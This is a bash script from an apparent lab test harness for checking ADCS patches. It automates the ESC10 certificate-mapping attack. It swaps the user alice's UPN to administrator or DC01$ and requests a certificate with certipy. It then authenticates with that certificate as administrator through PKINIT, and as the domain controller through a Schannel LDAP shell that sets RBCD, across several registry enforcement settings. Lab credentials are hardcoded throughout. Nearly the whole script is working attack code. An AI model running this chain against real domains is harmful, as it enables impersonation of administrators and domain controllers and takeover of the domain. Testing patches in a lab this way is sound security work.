#!/usr/bin/env bash
# Item 72 (ESC10 half) + item 69 use the shared UPN swap; this script covers
# ESC10 case 1 (SID-bearing User cert, PKINIT at SCBE 0/1) and case 2
# (Schannel by name at CMM 0x1F, 0x18 negative).
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/72b-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
push "$DC01_NAME" r3/ps/r3-22-dc-upn.ps1
: > "$OUT/run.log"
upn() { local a="$1" t="$2" u="${3:-administrator@lab.local}"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action '$a' -User alice -Upn '$u' -Tag '$t'" | tail -4; pull "$DC01_NAME" "C:\\lab\\export\\r3-upn-$t.txt" "$OUT/upn-$t.txt"; }
req_alice() { local out="$1" tpl="$2"; kali "rm -f $out.pfx $out.pem $out.der; timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template $tpl -out $out > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    if kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1; then log "CA warm at $i"; return 0; fi
    log "CA cold at $i"; sleep 60; done; return 1; }
req_ok() { local out="$1" tpl="$2" i; for i in 1 2 3 4 5; do req_alice "$out" "$tpl"; kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0; log "  $out req retry $i"; sleep 75; done; return 1; }

log "waiting for the CA to be warm"
wait_warm || log "warm wait failed"

log "case 1: alice UPN -> administrator, User template (SID extension = alice)"
upn set 72b-c1 | tee -a "$OUT/run.log"
req_ok esc10c1 User
upn restore 72b-c1r | tee -a "$OUT/run.log"
cert_inspect esc10c1; kali "cat esc10c1-carrier.txt" | tee -a "$OUT/run.log"
for scbe in 0 1 2; do
    set_dc "$scbe" '' "72b-c1-$scbe" | tail -2
    auth_pfx esc10c1.pfx "esc10c1-admin-$scbe" -username administrator -domain lab.local
done

log "case 2: alice UPN -> DC01\$@lab.local, User template, Schannel"
upn set 72b-c2 'DC01$@lab.local' | tee -a "$OUT/run.log"
req_ok esc10c2 User
upn restore 72b-c2r | tee -a "$OUT/run.log"
cert_inspect esc10c2; kali "cat esc10c2-carrier.txt" | tee -a "$OUT/run.log"
for cmm in 0x1F 0x18; do
    set_dc 2 "$cmm" "72b-c2-$cmm" | tail -2
    kali "printf 'whoami\\nset_rbcd DC01\$\\nexit\\n' | timeout 150 certipy auth -pfx esc10c2.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-esc10c2-$cmm.txt 2>&1; echo RC=\$? >> ldap-esc10c2-$cmm.txt"
    log "  CMM $cmm: $(kali "grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RBCD|error' ldap-esc10c2-$cmm.txt | head -3 | tr '\n' ' '")"
done
set_dc 2 0x18 "72b-restore" >/dev/null 2>&1

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item72b ESC10, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- UPN ---"; grep -aE 'upn_' "$OUT"/upn-72b-*.txt 2>/dev/null
  echo "--- case1 carriers ---"; cat "$OUT/kali/esc10c1-carrier.txt" 2>/dev/null
  echo "--- case1 auths ---"; for s in 0 1 2; do echo "[SCBE=$s]"; summary_auth "$OUT/kali/esc10c1-admin-$s.txt"; done
  echo "--- case2 carriers ---"; cat "$OUT/kali/esc10c2-carrier.txt" 2>/dev/null
  echo "--- case2 Schannel ---"; for c in 0x1F 0x18; do echo "[CMM $c]"; grep -aE 'u:LAB|Authenticated as|Failed|Server did not|RBCD|error|RC=' "$OUT/kali/ldap-esc10c2-$c.txt" 2>/dev/null | head -6; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM72B_DONE"
